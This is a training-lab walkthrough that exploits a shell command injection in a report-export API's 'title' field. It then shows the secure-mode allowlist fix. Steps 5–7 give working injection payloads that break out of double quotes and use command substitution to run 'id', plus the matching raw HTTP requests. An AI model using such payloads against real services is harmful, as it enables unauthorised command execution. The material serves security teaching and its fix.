# Walkthrough — Automation API: report export from a nested JSON body

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `report-api-01`
(Debian, `/bin/sh` = dash)

## 1. Get a key and read the request schema

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the schema of the export operation:

   ```bash
   curl -s $NX/api/openapi.json \
     | python3 -c 'import json,sys; p=json.load(sys.stdin)["paths"]; print(json.dumps(p["/v2/reports"], indent=1))'
   ```

   The body is a nested object: `type` (an enum), `period.from` / `period.to` (a date pattern), and
   `output.format` (an enum). `output.title` is only "a string of 1 to 200 characters": no pattern at all.
   The description also tells you where exports go: `GET /v2/reports/files/{name}`.

## 2. Use the endpoint normally

3. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
     -d '{"type":"availability","period":{"from":"2026-11-01","to":"2026-11-30"},"output":{"title":"November availability","format":"text"}}' \
     $NX/api/v2/reports
   ```

   The answer (`201 Created`) names the export file (`EXP-<date>-0004.txt`) and its `download` URL. Fetch it,
   and list the export folder:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/reports/files/EXP-20261203-0004.txt | head
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/reports/files
   ```

   The title you sent is printed at the top of the report: it went to the report generator as an argument.

4. The schema is enforced: `"from":"last month"` or `"format":"pdf"` answers `422 validation_failed`. The title
   is the one field it cannot help with.

## 3. Test the title

5. Put a double quote and an arithmetic expansion into the title:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
     -d '{"type":"availability","period":{"from":"2026-11-01","to":"2026-11-30"},"output":{"title":"Q4 $((6*7))"}}' \
     $NX/api/v2/reports
   ```

   Download the new export: its title reads `Q4 42`. A shell evaluated the title, inside double quotes
   (`$(( ))` works there; it would not inside single quotes). The export answer itself never shows command
   output, so send the output somewhere the API serves: the export folder.

## 4. Execute the objective

6. Close the quotes, run `id` with its output redirected into the export folder, and re-open the quotes so the
   rest of the command line stays valid:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
     -d '{"type":"availability","period":{"from":"2026-11-01","to":"2026-11-30"},"output":{"title":"x\"; id > exports/proof.txt; echo \""}}' \
     $NX/api/v2/reports
   ```

   In JSON the quote inside the title is written `\"`. The answer is still `201`.

7. Download the file the injected command wrote:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/reports/files/proof.txt
   ```

   It holds `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)`. Downloading it completes the lab.
   `"output":{"title":"Q4 $(id > exports/proof.txt)"}` works too, without breaking out of the quotes.

The same two requests as raw HTTP:

```http
POST /api/v2/reports HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"type":"availability","period":{"from":"2026-11-01","to":"2026-11-30"},"output":{"title":"x\"; id > exports/proof.txt; echo \""}}
```

```http
GET /api/v2/reports/files/proof.txt HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `report-api-01` serves (`reports.download`) a file from the export folder that contains `id`
output **and** the audit log shows `id` really ran inside a `reports.export` request in vulnerable mode. A title
that merely contains the text `uid=10001(` is printed in a report but does not count.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**, then **Reset lab environment** (this removes
   `proof.txt`).
2. The normal export from step 3 still works, in both formats.
3. The payload from step 6 now answers `400` with
   `"output.title may only contain letters, digits, spaces and . , : ( ) / _ + # -"`, and
   `GET /api/v2/reports/files/proof.txt` answers `404`.

## Why the fix works

```python
if not TITLE_RE.fullmatch(title):                       # allowlist: [A-Za-z0-9 .,:()/_+#-]{1,120}
    raise UserError(TITLE_RULE)
text = reportgen.build_report(rtype, start, end, title, author, data_dir)   # a library call: no shell
fd, tmp = tempfile.mkstemp(dir=exports, prefix=".tmp-")                     # name chosen by the service
...
os.replace(tmp, exports / name)
```

A JSON schema is only as strict as its weakest field: passing the schema did not make `title` safe for a shell.
Generating the report in-process means no field is ever parsed by a shell, and the service, not the caller,
decides which files appear in the export folder.
